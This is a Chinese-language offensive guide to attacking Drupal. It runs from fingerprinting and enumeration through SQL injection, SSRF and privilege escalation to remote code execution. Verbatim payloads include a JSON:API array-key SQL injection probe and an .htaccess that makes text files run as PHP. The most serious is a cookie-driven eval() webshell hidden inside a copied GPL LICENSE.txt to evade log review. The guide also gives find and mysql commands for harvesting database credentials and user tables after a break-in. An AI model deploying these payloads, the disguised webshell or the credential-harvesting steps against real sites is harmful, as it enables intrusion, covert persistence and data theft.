---
attack_surface: [注入类, 配置缺陷, 编码/序列化滥用]
impact: [远程代码执行, 权限提升, 信息泄露, 完整性破坏]
risk_level: 严重
prerequisites:
  - Drupal 版本、模块与 JSON:API / 配置同步暴露面的确认
  - 目标 Web 服务器与 PHP 运行方式（Apache + mod_php 场景）
  - 管理员、低权限账号与模块安装权限的可达性
  - 已授权的测试环境与可控的回调/上传端点
related_techniques:
  - sql-injection
  - ssrf
  - xss-cross-site-scripting
  - php-object-injection
  - file-upload
difficulty: 高级
tools:
  - curl
  - Burp Suite
  - droopescan
  - Drupalwned
  - phpggc
---

# Drupal — 从指纹枚举到配置同步后门与反序列化 RCE

> 关联文档：[XSS](../../User%20input/Reflected%20Values/XSS/README.md) · [SQL Injection](../../User%20input/Search/SQL%20Injection/README.md) · [SSRF](../../User%20input/Reflected%20Values/SSRF/README.md) · [Deserialization](../../User%20input/Structured%20objects/Deserialization/README.md) · [Apache](../../Web%20Servers%20%26%20Middleware/Apache/README.md)

---

# 0x01 原理与分类

## 1.0 TL;DR

Drupal 是一套以内容实体（node）为中心、通过模块和配置同步扩展的 CMS，本文覆盖从指纹枚举、内容层漏洞到管理员功能被转化为 PHP 执行的完整攻击面。典型攻击链是先用 meta、`/node/<id>`、`/CHANGELOG.txt` 与枚举接口定位版本和用户，再按暴露面选择 JSON:API filter 数组键注入（PostgreSQL）、oEmbed URL discovery SSRF、批量操作越权，或借 XSS 交给 Drupalwned 接管管理员；拿到管理员权限后，可通过 PHP Filter、后门模块或配置同步修改上传白名单，投放 `.htaccess` 与 `LICENSE.txt` webshell 获得 RCE；核心 gadget chain 则为任意贡献模块的 `unserialize()` sink 提供现成利用链。本文名词：`node` 是 Drupal 的内容实体（规范路由 `/node/<id>`），配置同步（configuration synchronization）是 Drupal 的 YAML 配置导出/导入机制，`JSON:API` 是核心 REST 资源，`PHP Filter` 是允许内容嵌入 PHP 的旧模块，gadget chain 指反序列化时自动触发的对象链。

## 1.1 攻击面

| 攻击面 | 入口 | 认证要求 | 直接后果 |
|---|---|---|---|
| 指纹与信息枚举 | meta、`/node/<id>`、`/CHANGELOG.txt`、`/user/register`、`/node/FUZZ`、`/config/sync/*.yml` | 多数无需认证 | 版本、用户名、启用模块与服务配置泄露 |
| JSON:API filter 数组键注入 | `/jsonapi/node/<type>` 的 `filter[...][condition][value]` 数组键 | 无需认证（匿名可利用），但需 JSON:API 资源暴露 | SQL 语法进入 PostgreSQL 查询，可用响应差异确认 |
| oEmbed URL discovery SSRF | Remote video 媒体项的 URL 字段 | 可创建或编辑 Remote video | 服务器向攻击者控制的 discovery/callback URL 发起请求 |
| 批量内容操作越权 | `/admin/content` 或 Views 批量操作 | 低权限且可编辑内容 | 越权发布、取消发布、置顶或设置 sticky |
| Drupalwned | 已有 XSS 执行点 | 依赖 XSS 所在会话 | 创建管理员、上传后门模板、RCE |
| PHP Filter / 后门模块 | 管理后台、模块安装页 | 管理员或模块安装权限 | 内容或模块中的 PHP 代码执行 |
| 配置同步后门 | 单条导出/导入 + Add Document | 管理员 | 修改上传白名单并投放 webshell，RCE |
| Field UI 回调注入 | `field_ui_table` 行的 `#region_callback` | 至少一条已知利用路径无需认证（需贡献/自定义模块入口）；核心表单管理员限定 | 调用 PHP callable |
| 核心 gadget chain + 模块 sink | 贡献/自定义模块的 `unserialize()` | 取决于 sink | PHP 对象注入 → RCE |
| 后利用信息收集 | 已获得的 shell 或文件读取 | 已有本地访问 | `settings.php` 凭据、用户表 |

## 1.2 分类依据

按“攻击者所需权限 + 信任边界”划分，本文的入口分为四层：

- **内容层入口**：JSON:API filter 键注入、oEmbed URL discovery SSRF、批量操作越权。它们不需要管理员，问题出在核心对内容、URL 或批量动作的处理；其中 SQL 注入只影响 PostgreSQL，SSRF 依赖媒体 URL discovery 路径，批量越权依赖 `/admin/content` 或 Views 的批量动作暴露。
- **客户端起点**：Drupalwned 把既有的 XSS 当作脚本执行环境，再把管理员浏览器或会话转化为管理员账号与后门模板；影响上限由 XSS 上下文和目标权限决定。
- **管理功能与配置层**：PHP Filter、手动安装 PHP Filter、后门模块、配置同步后门。它们都需要管理员或模块安装权限，但把“管理功能”转化为代码执行；配置同步链还额外依赖 Apache 的 `.htaccess` 与 mod_php 行为。
- **核心原语**：Field UI render-array callback injection 与核心 gadget chain 都不是直接可利用的入口。前者需要贡献/自定义模块把不可信数据送进 `#region_callback`，后者需要贡献/自定义模块提供 `unserialize()` sink；核心只提供数据到代码的边界或现成对象链。

信息收集与后利用贯穿前后：枚举决定后续攻击面，拿到 shell 后再从 `settings.php` 与用户表收集凭据。检测顺序应先确认版本、JSON:API、oEmbed 媒体权限与配置同步暴露面，再看管理员功能与核心原语；不要用“没有管理员账号”否定内容层漏洞，也不要用“核心不可直接利用”否定 gadget chain 与模块 sink 的组合。

---

# 0x02 检测 / 前置条件

## 2.1 侦察与指纹

先在响应里找 Drupal 特征。meta 生成器是成本最低的指纹：

```bash
curl https://www.drupal.org/ | grep 'content="Drupal'
```

`node` 是 Drupal 的内容实体，文章和页面都属于该类型 [Drupal 文档 — Content Entities and Fields](https://www.drupal.org/docs/user_guide/en/planning-data-types.html)；规范路径通常是 `/node/<nodeid>`，但站点可以设置 URL alias，让访问者看到更友好的 URL [Drupal 文档 — Concept: Paths, Aliases, and URLs](https://www.drupal.org/docs/user_guide/en/content-paths.html)。

```bash
curl drupal-site.com/node/1
```

版本优先读 `/CHANGELOG.txt`：

```bash
curl -s http://drupal-site.local/CHANGELOG.txt | grep -m2 ""

Drupal 7.57, 2018-02-21
```

> [!TIP]
> 较新的 Drupal 安装默认阻止访问 `CHANGELOG.txt` 和 `README.txt`。

自动化指纹可用 droopescan：

```bash
droopescan scan drupal -u http://drupal-site.local
```

它会尝试识别 CMS 版本、插件和主题；输出的是「可能版本」，版本与漏洞的对应关系必须人工核实 [droopescan](https://github.com/SamJoan/droopescan)。工具说明见 A.3。

## 2.2 前置条件与限制

| 场景 | 前置条件 | 限制与边界 |
|---|---|---|
| 用户名 / 隐藏节点枚举 | 站点开放注册、密码重置或可区分的 profile 响应；节点 ID 可遍历 | 统一错误页、限速、CAPTCHA、验证邮件与别名会降低枚举效果 |
| 配置同步文件泄露 | 配置同步目录被 Web 服务器映射到可访问路径 | 正常部署把 sync 目录放在 Web 根之外；403/404 不能单独证明不存在 |
| JSON:API SQL 注入 | PostgreSQL；JSON:API 资源暴露；存在已发布内容类型 | MySQL/MariaDB 不适用；内容类型缺失、JSON:API 关闭或其他数据库时结果不确定 |
| oEmbed URL discovery SSRF | 可创建或编辑 Remote video；URL discovery 路径可达 | `providers.json` 中的普通 provider 不构成该路径；修复后需配置 trusted hosts |
| 批量内容操作越权 | 低权限账号可编辑内容，并能访问 `/admin/content` 或 Views 批量操作 | 仅能看到动作不等于可执行；修复版本要求 Administer content |
| Drupalwned | 已有 XSS 执行点；目标版本在工具文档范围内 | 文档目标为 7.x–10.x；11.x 适用性需另行验证 |
| PHP Filter（旧版） | Drupal 8 之前；管理员登录并启用 PHP Filter | 8 起默认不安装；`/modules/php` 的 403 只是线索 |
| 手动安装 PHP Filter | 模块上传/安装权限；Available updates 页面 | 现代 Drupal 默认不允许仅通过 Web 安装模块 |
| 后门模块 | 可访问 `/admin/modules/install`；`.htaccess` 生效 | 依赖 Apache 与 AllowOverride；后门文件路径随包结构变化 |
| 配置同步 webshell | 管理员；配置同步单条导入；Media/Media Library；Add Document 可用 | 依赖 Apache + mod_php、可写 `.htaccess`、允许 `htaccess` 扩展名 |
| Field UI 回调注入 | 受影响核心版本（8.9.0–10.6.18、11.0.0–11.3.18、11.4.0–11.4.9）；贡献/自定义模块提供不可信数据入口 | 核心表单管理员限定；公告称至少一条已知利用路径无需认证；单参数 callable；字符串函数会 TypeError |
| 核心 gadget chain | 贡献/自定义模块存在 `unserialize()` sink；版本未修复 | 核心本身不可直接利用；修复版本 10.2.11 / 10.3.9 / 11.0.8 / 7.102（Drupal 7 仅受 SA-CORE-2024-008 影响） |
| 后利用 | 已获得命令执行或文件读取；数据库凭据 | 数据库驱动、表前缀与哈希格式因站点而异 |

---

# 0x03 信息收集与枚举

## 3.1 用户名枚举

### 3.1.1 机制

Drupal 默认有 `Anonymous` 与 `Authenticated user` 两个角色；安装 profile 可能另外创建 `Administrator` 角色，权限和额外角色由站点配置 [Drupal 文档 — Users, Roles, and Permissions](https://www.drupal.org/docs/user_guide/en/user-concept.html)：

1. **Administrator**：对 Drupal 站点拥有完全控制权。
2. **Authenticated User**：可以登录，并按权限执行添加、编辑文章等操作。
3. **Anonymous**：所有站点访客；默认只允许阅读帖子。

用户名枚举依赖不同响应：已存在用户与不存在用户在注册、密码重置或 profile 页上可能产生可区分的状态码、正文、重定向或时序。

### 3.1.2 怎么用

- **Profile probing**：请求 `/user/1`、`/user/2`、`/user/3`，比较状态码、正文、重定向和时序；只有站点返回可区分响应时才可用于枚举。
- **Registry**：访问 `/user/register`，尝试创建用户名；如果名称已被占用，服务器会在错误中提示。
- **Reset password**：尝试重置某个用户的密码；如果用户不存在，错误消息会明确提示。

### 3.1.3 条件与失败场景

- Profile probing 只在响应可区分时有效；统一的 200、重定向或通用错误页会使该方法失效。
- 注册可能被关闭、需要审批或验证邮件；重复用户名的错误可能被隐藏。
- 密码重置可能返回统一提示，或受限于限速、CAPTCHA 和邮件发送策略。
- 时序比较需要多次采样；网络抖动和缓存会掩盖差异。
- 枚举出用户名不等于拿到凭据，仍需口令攻击或其他漏洞配合。

## 3.2 隐藏节点枚举

### 3.2.1 机制

`/node/<id>` 是 Drupal 内容实体的规范路径。站点可能使用 URL alias 隐藏规范路径，但规范路径本身仍可能存在，也可能被重定向或 403 掩盖 [Drupal 文档 — Concept: Paths, Aliases, and URLs](https://www.drupal.org/docs/user_guide/en/content-paths.html) [Drupal 文档 — Content Entities and Fields](https://www.drupal.org/docs/user_guide/en/planning-data-types.html)。

### 3.2.2 怎么用

在 `/node/FUZZ` 中枚举数字，`FUZZ` 取 1 到 1000 之类的范围，逐一检查响应。

### 3.2.3 条件与失败场景

- 只覆盖数字 ID；节点 ID 不连续，空号属正常现象。
- 使用别名的站点仍可能保留 `/node/<id>`；反过来，规范路由也可能被重定向到别名。
- 未发布或受访问控制的节点会返回 403/404；这不能证明节点不存在。
- 顺序请求会产生大量日志和告警；先确认授权范围与限速。

## 3.3 配置同步与模块信息泄露

### 3.3.1 机制

配置同步目录如果被 Web 服务器暴露，可直接读取启用模块和服务配置 [Intigriti 推文](https://twitter.com/intigriti/status/1439192489093644292)。`core.extension.yml` 列出启用的模块，`core.services.yml` 暴露服务定义，模块自身的 yml（例如 `swiftmailer.transport.yml`）可能包含传输配置。

### 3.3.2 怎么用

```bash
# Technique shared by Intigriti; see reference 5
#Get info on installed modules
curl https://example.com/config/sync/core.extension.yml
curl https://example.com/core/core.services.yml

# Download content from files exposed in the previous step
curl https://example.com/config/sync/swiftmailer.transport.yml
```

### 3.3.3 条件与失败场景

- 前提是配置同步目录被 Web 服务器暴露；正常部署应把它放在 Web 根之外。
- 403/404 可能表示目录被阻断、路径不对或文件不存在，不能单独作为结论。
- 读到的 yml 可能是不完整、过期或仅用于导出的副本；不要据此直接推断模块可利用性。
- 配置中可能含服务参数和传输设置，但能否进一步利用取决于模块与站点配置。

## 3.4 后利用信息收集：settings.php 与用户表导出

### 3.4.1 机制

拿到命令执行或文件读取后，先找 `settings.php` 中的盐和数据库连接，再从数据库导出用户。`settings.php` 的输出重点包括 `drupal_hash_salt`、`database`、`username`、`password`、`host`、`port`、`driver` 和 `prefix`。

### 3.4.2 怎么用

```bash
find / -name settings.php -exec grep "drupal_hash_salt\|'database'\|'username'\|'password'\|'host'\|'port'\|'driver'\|'prefix'" {} \; 2>/dev/null
```

```bash
mysql -u drupaluser --password='2r9u8hu23t532erew' -e 'use drupal; select * from users'
```

数据库命令假设已经拿到凭据；示例密码是占位值，实际使用时替换为从 `settings.php` 读到的值。

### 3.4.3 条件与失败场景

- `find` 需要本地命令执行或文件读取权限；仅靠 Web 请求不能直接执行。
- 同一主机可能有多个站点目录；结果要按路径归属到目标实例。
- `driver` 可能不是 MySQL；数据库命令需替换为对应客户端与语法。
- 表可能带 `prefix`；`users` 表名要按前缀调整。
- 用户表保存的是密码哈希而不是明文；破解成本取决于算法与口令强度。
- 连接数据库可能留下日志；只在授权范围内操作。

---

# 0x04 JSON:API filter 数组键 SQL 注入（PostgreSQL）

## 4.1 JSON:API filter 数组键注入

### 4.1.1 机制

当站点使用 PostgreSQL 且暴露 JSON:API 资源时，`filter[...][condition][value]` 后面的数组键也会进入查询，检查重点在数组键而不只是提交的值。核心数据库占位符缺陷允许把 SQL 语法放在该键中传到 PostgreSQL。受影响的未修复核心版本由 SA-CORE-2026-004 处理；MySQL/MariaDB 站点不适用 [SA-CORE-2026-004](https://www.drupal.org/sa-core-2026-004) [F5 Labs 分析](https://www.f5.com/labs/articles/drupal-core-cve-2026-9082-active-exploitation-confirmed-within-days-of-disclosure)。

### 4.1.2 怎么用（payload 原样）

先找已发布内容类型：`/jsonapi/node/`。请求头使用 `Accept: application/vnd.api+json`。普通过滤与等价的真/假条件对比如下：

```text
GET /jsonapi/node/article?filter[f][condition][path]=title&filter[f][condition][operator]=IN&filter[f][condition][value][0]=probe
GET /jsonapi/node/article?filter[f][condition][path]=title&filter[f][condition][operator]=IN&filter[f][condition][value][1))/**/OR/**/TRUE/**/OR/**/1=1/**/OR/**/((1=1]=probe
```

第二条把 payload 放在 `[value][1))...` 的数组键里；用假条件作第二个对照，比较响应体而不是只看状态码。若响应出现可重复差异，即可在不提取数据的情况下确认缺陷。

### 4.1.3 条件与失败场景

- 只影响 PostgreSQL；MySQL/MariaDB 站点不适用。
- JSON:API 必须启用且资源暴露；目标内容类型必须存在已发布内容。
- 内容类型缺失、JSON:API 关闭或使用其他数据库后端时，测试结果不确定。
- 具体受影响与修复版本以公告为准，见 [SA-CORE-2026-004](https://www.drupal.org/sa-core-2026-004)；公告明确该缺陷可由匿名用户利用（"can be exploited by anonymous users"），JSON:API 资源是否暴露决定实际可达性。
- 响应差异必须可重复；缓存、代理或统一错误页会掩盖差异。
- 通用 SQL 注入的确认与利用流程参见 [SQL Injection](../../User%20input/Search/SQL%20Injection/README.md)。

---

# 0x05 oEmbed URL discovery SSRF

## 5.1 oEmbed URL discovery SSRF

### 5.1.1 机制

有 Remote video 媒体项创建或编辑权限的用户，其 URL 字段可触发 oEmbed discovery。托管一个带 discovery link 的页面：

```html
<link rel="alternate" type="application/json+oembed" href="https://callback.example/oembed">
```

把页面 URL 作为媒体源提交，观察 Drupal 服务器是否分别请求 discovery URL 和 callback URL。即使媒体表单随后拒绝该项，服务器可能已经抓取过 discovery URL。

### 5.1.2 怎么用

1. 在攻击者控制的主机上放置带上述 discovery link 的页面。
2. 以可创建或编辑 Remote video 的账号打开媒体表单，把该页面 URL 填入媒体源。
3. 在攻击者控制的 discovery 与 callback 端点上观察来自 Drupal 服务器的请求；使用自己可控的域名和日志。
4. 媒体表单返回错误时也要检查日志；抓取可能发生在最终校验之前。

### 5.1.3 条件与失败场景

- 需要能创建或编辑 Remote video 媒体项；没有该权限时入口不可用。
- 问题依赖 URL discovery；`providers.json` 中的普通 provider 不构成该路径。
- 必须使用攻击者可控的端点确认，不能仅凭页面回显判断 SSRF。
- 修复后，使用 URL discovery 的站点需要在 `settings.php` 中配置 `media_oembed_discovery_trusted_host_patterns` [SA-CORE-2026-008](https://www.drupal.org/sa-core-2026-008)。
- 受影响版本与请求流细节见 [SA-CORE-2026-008](https://www.drupal.org/sa-core-2026-008)、[Drupal issue #3589392](https://www.drupal.org/project/drupal/issues/3589392)。
- 通用请求伪造流程参见 [SSRF](../../User%20input/Reflected%20Values/SSRF/README.md)。

---

# 0x06 批量内容操作越过编辑权限

## 6.1 批量内容操作越权

### 6.1.1 机制

低权限账号只要能编辑内容并访问 `/admin/content` 或带批量操作的 Views 页面，就可能通过批量动作修改本无权单独编辑的字段。受影响版本上，**Publish content**、**Unpublish content**、**Promote content to front page**、**Make content sticky**、**Make content unsticky**、**Remove content from front page** 等批量动作可改变这些字段；修复后的版本要求 **Administer content** 才能执行这些核心动作 [SA-CORE-2025-002](https://www.drupal.org/sa-core-2025-002)。

### 6.1.2 怎么用

1. 准备一个测试节点，记录其发布状态、置顶与 sticky 字段。
2. 用低权限账号在 `/admin/content` 或 Views 批量操作中对该节点执行一个动作。
3. 用独立读取（另一次请求或另一个账号）核对节点状态。
4. 对照通过该节点编辑表单执行同一变更的结果；应被拒绝的操作若在批量动作中成功，即构成越权。

### 6.1.3 条件与失败场景

- 需要低权限账号可编辑内容，并能访问 `/admin/content` 或 Views 批量操作入口。
- 仅能看到批量动作不等于能执行；权限与表单校验可能阻止提交。
- 修复版本要求 Administer content；版本与修复范围按公告确认。
- 动作可见性不是证据，必须用独立读取验证节点状态。
- Views 批量操作是否暴露取决于站点配置；没有 Views 页面不代表 `/admin/content` 不可用。

---

# 0x07 Drupalwned：从 XSS 到 RCE

## 7.1 Drupalwned 的 XSS 利用链

### 7.1.1 机制

`Drupalwned` 是把 XSS 升级为 RCE 或其他严重影响的利用脚本；文档标注的目标包括 Drupal 7.x 到 10.x。它支持两类能力 [nowak0x01 论文](https://nowak0x01.github.io/papers/76bc0832a8f682a7e0ed921627f85d1d.html) [Drupalwned](https://github.com/nowak0x01/Drupalwned)：

- **Privilege Escalation**：在 Drupal 中创建管理员用户。
- **(RCE) Upload Template**：向 Drupal 上传带后门的自定义模板。

### 7.1.2 怎么用

在已获得 XSS 执行点的会话中，按工具文档选择链：先用提权链创建管理员账号，再用模板上传链投放后门模板。具体命令、参数与会话前提以工具仓库和论文为准 [Drupalwned](https://github.com/nowak0x01/Drupalwned) [nowak0x01 论文](https://nowak0x01.github.io/papers/76bc0832a8f682a7e0ed921627f85d1d.html)。

### 7.1.3 条件与失败场景

- 必须先有 XSS 执行点；没有 XSS 就没有脚本执行起点。
- 工具文档标注的目标到 10.x 为止；11.x 的适用性需另行验证。
- 创建管理员或上传模板受目标权限、CSRF 防护和会话状态影响。
- 影响可能是 RCE 或其他 critical impact，取决于所用链与目标配置。
- XSS 的通用利用与上下文参见 [XSS 专题](../../User%20input/Reflected%20Values/XSS/README.md)。

---

# 0x08 管理功能到 PHP 代码执行

拿到 Drupal 管理控制台后，以下管理功能可用于落地 PHP 代码：旧版 PHP Filter、手动安装 PHP Filter、后门模块，以及配置同步 + Add Document 上传链。前三条依赖管理员或模块安装权限；最后一条把管理员能力转化为 webshell。

## 8.1 PHP Filter 模块（Drupal 7 及以前）

### 8.1.1 机制

> [!WARNING]
> 在 Drupal 8 之前的版本，管理员可以登录并启用 `PHP filter` 模块，该模块“允许嵌入的 PHP 代码/片段被求值”。从 Drupal 8 起，该模块默认不安装。

请求 `/modules/php` 返回 `403` 可能说明 PHP Filter 模块存在但目录列表被拒绝；这只是线索，不是存在性的唯一证据。

### 8.1.2 怎么用（payload 原样）

1. 请求 **`/modules/php`**。`403` 响应可能说明 PHP Filter 模块存在，但目录列表被拒绝。
   1. 如有必要且已获授权，打开 `Modules`，启用 `PHP Filter`，选择 `Save configuration`。
2. 选择 `Add content`，选择 `Basic Page` 或 `Article`，填入 **PHP 后门**，把文本格式选为 `PHP code`，选择 `Preview`。
3. 请求新建的节点触发执行：

```bash
curl http://drupal.local/node/3
```

### 8.1.3 条件与失败场景

- 仅适用于 Drupal 8 之前的版本；8 起 PHP Filter 默认不安装。
- 需要管理员登录并启用模块；没有模块启用权限时不可用。
- `PHP code` 文本格式必须可用；格式被禁用时下拉框不会出现该选项。
- `/modules/php` 的 403 可能由其他访问控制引起，不能单独作为模块存在的证明。
- 实际执行效果取决于填入的 PHP 后门内容，以及节点是否发布、是否可访问。

## 8.2 手动安装 PHP Filter 模块（Drupal 8 及以上，需匹配模块版本）

### 8.2.1 机制

从 Drupal 8 起，**PHP Filter** 模块默认不安装；要使用该功能必须先安装模块 [B19 原文](https://therealcoiffeur.com/b19.html)（[PDF 镜像](https://github.com/therealcoiffeur/Blogposts/blob/main/Websites/therealcoiffeur.com/2024-05-01_B19.pdf)）。模块本身的 release 见 [php 8.x-1.1 release](https://www.drupal.org/project/php/releases/8.x-1.1)。

> [!WARNING]
> 下面两种模块安装技术只适用于旧版或显式开启的管理工作流。默认安装后的现代 Drupal 不允许仅通过 Web 界面安装模块。

### 8.2.2 怎么用

1. 下载与目标核心兼容的 PHP 模块版本（源示例为 `php-8.x-1.1`，release 页标注 Works with Drupal `^8 || ^9`；该版本已被标记 Insecure，更新的是 `php-8.x-1.2`，支持 `^9 || ^10`）：

```bash
wget https://ftp.drupal.org/files/projects/php-8.x-1.1.tar.gz
```

2. 下载后打开 **`Administration`** > **`Reports`** > **`Available updates`**。
3. 点击 **`Browse`**，选择下载目录中的文件，然后点击 **`Install`**。
4. 安装完成后，点击 **`Content`** 并创建新的 basic page，操作与 Drupal 7 示例类似；同样要**从 `Text format` 下拉框选择 `PHP code`**。

### 8.2.3 条件与失败场景

- 需要模块上传/安装权限，以及可用的 Available updates 页面。
- 模块版本必须与核心兼容：`php-8.x-1.1` 支持 Drupal 8/9，`php-8.x-1.2` 支持 Drupal 9/10；Drupal 11 没有对应 release，需另找兼容版本。
- 现代 Drupal 默认不允许仅通过 Web 界面安装模块；该路径只在旧版或显式开启的管理工作流中成立，后门模块路径同样受此限制。
- 安装完成后，节点创建与触发流程与 8.1 相同。

## 8.3 后门模块

### 8.3.1 机制

历史上可以在下载模块后加入后门，再安装修改过的包。示例：下载 **Turnstile** 模块归档，加入 PHP 后门，并用 `.htaccess` 允许直接访问 PHP 文件。

### 8.3.2 怎么用（payload 原样）

```html
<IfModule mod_rewrite.c> RewriteEngine On RewriteBase / </IfModule>
```

> [!WARNING]
> 原文称该片段用于允许直接访问 PHP 文件，但片段本身只打开 `mod_rewrite` 并设置 `RewriteBase /`，没有 `SetHandler`、`AddHandler` 或访问控制指令；能否直接访问 PHP 文件取决于目标 Apache 的既有配置，需另行核对。

1. 下载 [Cloudflare Turnstile](https://www.drupal.org/project/turnstile) 模块归档。
2. 在包内加入 PHP 后门，并按目标环境放置 `.htaccess`。
3. 打开 **`http://drupal.local/admin/modules/install`** 安装修改过的模块。
4. 访问 **`/modules/turnstile/back.php`** 执行后门。

### 8.3.3 条件与失败场景

- 需要可用的模块安装页面与安装权限；现代 Drupal 默认不允许仅通过 Web 安装模块（见 8.2 的警告）。
- `.htaccess` 必须被 Apache 读取，且 `AllowOverride` 允许其中的指令；Nginx 或禁止覆盖的目录不适用。
- 后门文件路径随模块包结构变化；`/modules/turnstile/back.php` 只是示例。
- 片段本身只启用 rewrite；直接访问 PHP 文件是否成立取决于目标 Apache 配置，不能仅凭该片段推断。

## 8.4 配置同步后门与 Add Document webshell

### 8.4.1 机制

配置同步（Configuration synchronization）允许管理员导出和导入单条配置。该配置同步后门方法由 [Coiffeur0x90](https://twitter.com/Coiffeur0x90) 分享，原始文章见 [B19 原文](https://therealcoiffeur.com/b19.html)（[PDF 镜像](https://github.com/therealcoiffeur/Blogposts/blob/main/Websites/therealcoiffeur.com/2024-05-01_B19.pdf)）。攻击链分两部分：先修改 `system.file.yml` 的 `allow_insecure_uploads` 与文档字段的 `file_extensions`，再通过 Add Document 上传 `.htaccess`（让 `.txt` 文件按 PHP 执行）和伪装成 `LICENSE.txt` 的 cookie webshell。

一旦 webshell 落在服务器上，命令通过 `$_COOKIE` 提交，访问日志中的请求看起来只是对文本文件的普通 `GET`。Drupal 核心自带较大的 `core/LICENSE.txt`（Drupal 11.x 中约 17.6 KB、339 行），把一小段 PHP 插进复制的许可证文件，在表面审查下不容易被发现 [drupal/core/LICENSE.txt (11.x)](https://github.com/drupal/drupal/blob/11.x/core/LICENSE.txt)。

### 8.4.2 怎么用（payload 原样）

**第 1 步：启用 Media 与 Media Library。** 在 `Extend` 菜单（`/admin/modules`）中激活已安装模块；如果 Media 与 Media Library 被禁用，启用它们。启用前两个模块的复选框均未勾选；测试实例为 Drupal 10.2.6，启用后页面提示：`2 modules have been enabled: Media, Media Library. Configure related permissions.`

**第 2 步：修改 `system.file.yml`。** 使用配置同步的单条导出/导入页：

```text
/admin/config/development/configuration/single/export
/admin/config/development/configuration/single/import
```

在 Single export 中选择 Configuration type `Simple configuration`、Configuration name `system.file`，导出 YAML；把 `allow_insecure_uploads` 从 `false` 改为 `true`，再在 Single import 粘贴并 Import。修改前：

```yaml

...

allow_insecure_uploads: false

...

```

修改后：

```yaml

...

allow_insecure_uploads: true

...

```

导出内容还包括 `_core.default_config_hash`、`default_scheme`、`temporary_maximum_age` 等字段；导入时保持这些字段的原值。

**第 3 步：修改文档字段的 `file_extensions`。** 对应配置文件为 `field.field.media.document.field_media_document.yml`。在 Single export 中选择 Configuration type `Field`、Configuration name `Document (media.document.field_media_document)` 并导出 YAML；在 Single import 中把 `file_extensions` 改为包含 `htaccess` 后导入。修改前：

```yaml

...

  file_directory: '[date:custom:Y]-[date:custom:m]'
  file_extensions: 'txt rtf doc docx ppt pptx xls xlsx pdf odf odg odp ods odt fodt fods fodp fodg key numbers pages'

...
```

修改后：

```yaml
...

  file_directory: '[date:custom:Y]-[date:custom:m]'
  file_extensions: 'htaccess txt rtf doc docx ppt pptx xls xlsx pdf odf odg odp ods odt fodt fods fodp fodg key numbers pages'

...

```

> 原博客没有使用这一点，但指出任意 `file_directory` 值可能造成 Drupal 文件系统树内的路径穿越。

`file_directory` 的日期 token 决定文件落盘到 `sites/default/files/<年>-<月>/`；示例路径为 `sites/default/files/2024-05/`。

**第 4 步：通过 Add Document 上传 `.htaccess`。** 打开 `/media/add/document`。文件字段的允许类型列表在修改后包含 `htaccess`：

```text
htaccess txt rtf doc docx ppt pptx xls xlsx pdf odf odg odp ods odt fodt fods fodp fodg key numbers pages
```

文件内容为：

```apache
<Files *>
  SetHandler application/x-httpd-php
</Files>

# Vroum! Vroum!
# We reactivate PHP engines for all versions in order to be targetless.
<IfModule mod_php.c>
  php_flag engine on
</IfModule>
<IfModule mod_php7.c>
  php_flag engine on
</IfModule>
<IfModule mod_php5.c>
  php_flag engine on
</IfModule>
```

选择该文件，保持 `Published` 勾选，点击 `Save`。请求以 multipart 发送，关键部分为：

```http
POST /media/add/document?element_parents=field_media_document/widget&ajax_form=1&_wrapper_format=drupal_ajax HTTP/1.1
Host: 127.0.0.1
Content-Type: multipart/form-data; boundary=<boundary>

Content-Disposition: form-data; name="files[field_media_document_0]"; filename=".htaccess"
Content-Type: text/plain

<Files *>
  SetHandler application/x-httpd-php
</Files>

# Vroum! Vroum!
# We reactivate PHP engines for all versions in order to be targetless.
<IfModule mod_php.c>
  php_flag engine on
</IfModule>
<IfModule mod_php7.c>
  php_flag engine on
</IfModule>
<IfModule mod_php5.c>
  php_flag engine on
</IfModule>
```

文件落在 `sites/default/files/2024-05/.htaccess`（308 字节），内容与上传 payload 一致：

```text
$ cat .htaccess
<Files *>
  SetHandler application/x-httpd-php
</Files>

# Vroum! Vroum!
# We reactivate PHP engines for all versions in order to be targetless.
<IfModule mod_php.c>
  php_flag engine on
</IfModule>
<IfModule mod_php7.c>
  php_flag engine on
</IfModule>
<IfModule mod_php5.c>
  php_flag engine on
</IfModule>
```

上传表单的文件选择框可能显示 `htaccess.txt`，而拦截请求的 `filename` 为 `.htaccess`；实际落盘名以请求中的 filename 为准。测试时按目标允许的扩展名调整，不要假设表单显示名就是最终文件名。

**第 5 步：上传 `LICENSE.txt` webshell。** 再次使用 `/media/add/document`，把 8.4.1 描述的 LICENSE payload（见下）保存为 `LICENSE.txt` 后上传。请求的 multipart 部分为：

```text
Content-Disposition: form-data; name="files[field_media_document_0]"; filename="LICENSE.txt"
Content-Type: text/plain

GNU GENERAL PUBLIC LICENSE
Version 2, June 1991
...
```

响应为 `200`，Drupal AJAX 返回 `ManagedFile` 的 `uploadAjaxCallback`。上传后目录中同时存在两个文件：

```text
$ ls -al
-rw-rw-r-- 1 root     root       308 May  4 18:36 .htaccess
-rw-rw-r-- 1 www-data www-data 18536 May  4 18:44 LICENSE.txt
```

`LICENSE.txt` 中插入 payload 的段落如下（其余为 GPL v2 原文）：

```txt

...

this License, you may choose any version ever published by the Free Software
Foundation.

<?php

# We inject our payload into the cookies so that in the logs of the compromised
# server it shows up as having been requested via the GET method, in order to
# avoid raising suspicions.
if (isset($_COOKIE["89e127753a890d9c4099c872704a0711bbafbce9"])) {
    if (!empty($_COOKIE["89e127753a890d9c4099c872704a0711bbafbce9"])) {
        eval($_COOKIE["89e127753a890d9c4099c872704a0711bbafbce9"]);
    } else {
        phpinfo();
    }
}

?>

  10. If you wish to incorporate parts of the Program into other free
programs whose distribution conditions are different, write to the author

...

```

**第 6 步：与 webshell 交互。** 不设置 cookie 时，PHP 分支不执行，浏览器直接看到许可证文本：

```text
GNU GENERAL PUBLIC LICENSE
Version 2, June 1991
...
```

设置 cookie 后，cookie 值会被 `eval()` 执行。以下请求执行 `system('id')`（`%3b` 是 `;` 的 URL 编码）：

```http
GET /Projects/drupal-10.2.6/sites/default/files/2024-05/LICENSE.txt HTTP/1.1
Host: 127.0.0.1
Cookie: 89e127753a890d9c4099c872704a0711bbafbce9=system('id')%3b
```

响应中的命令输出：

```text
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

访问日志中，该请求只显示为对 `.txt` 的普通 GET：

```text
localhost:80 192.168.65.1 - - [04/May/2024:18:48:14 +0000] "GET /Projects/drupal-10.2.6/sites/default/files/2024-05/LICENSE.txt HTTP/1.1" 200 18410 "-" "-"
```

### 8.4.3 条件与失败场景

- 需要管理员访问配置同步的单条导出/导入页；没有管理员会话时链路不成立。
- Media 与 Media Library 必须可启用；Document 媒体类型与字段必须存在。
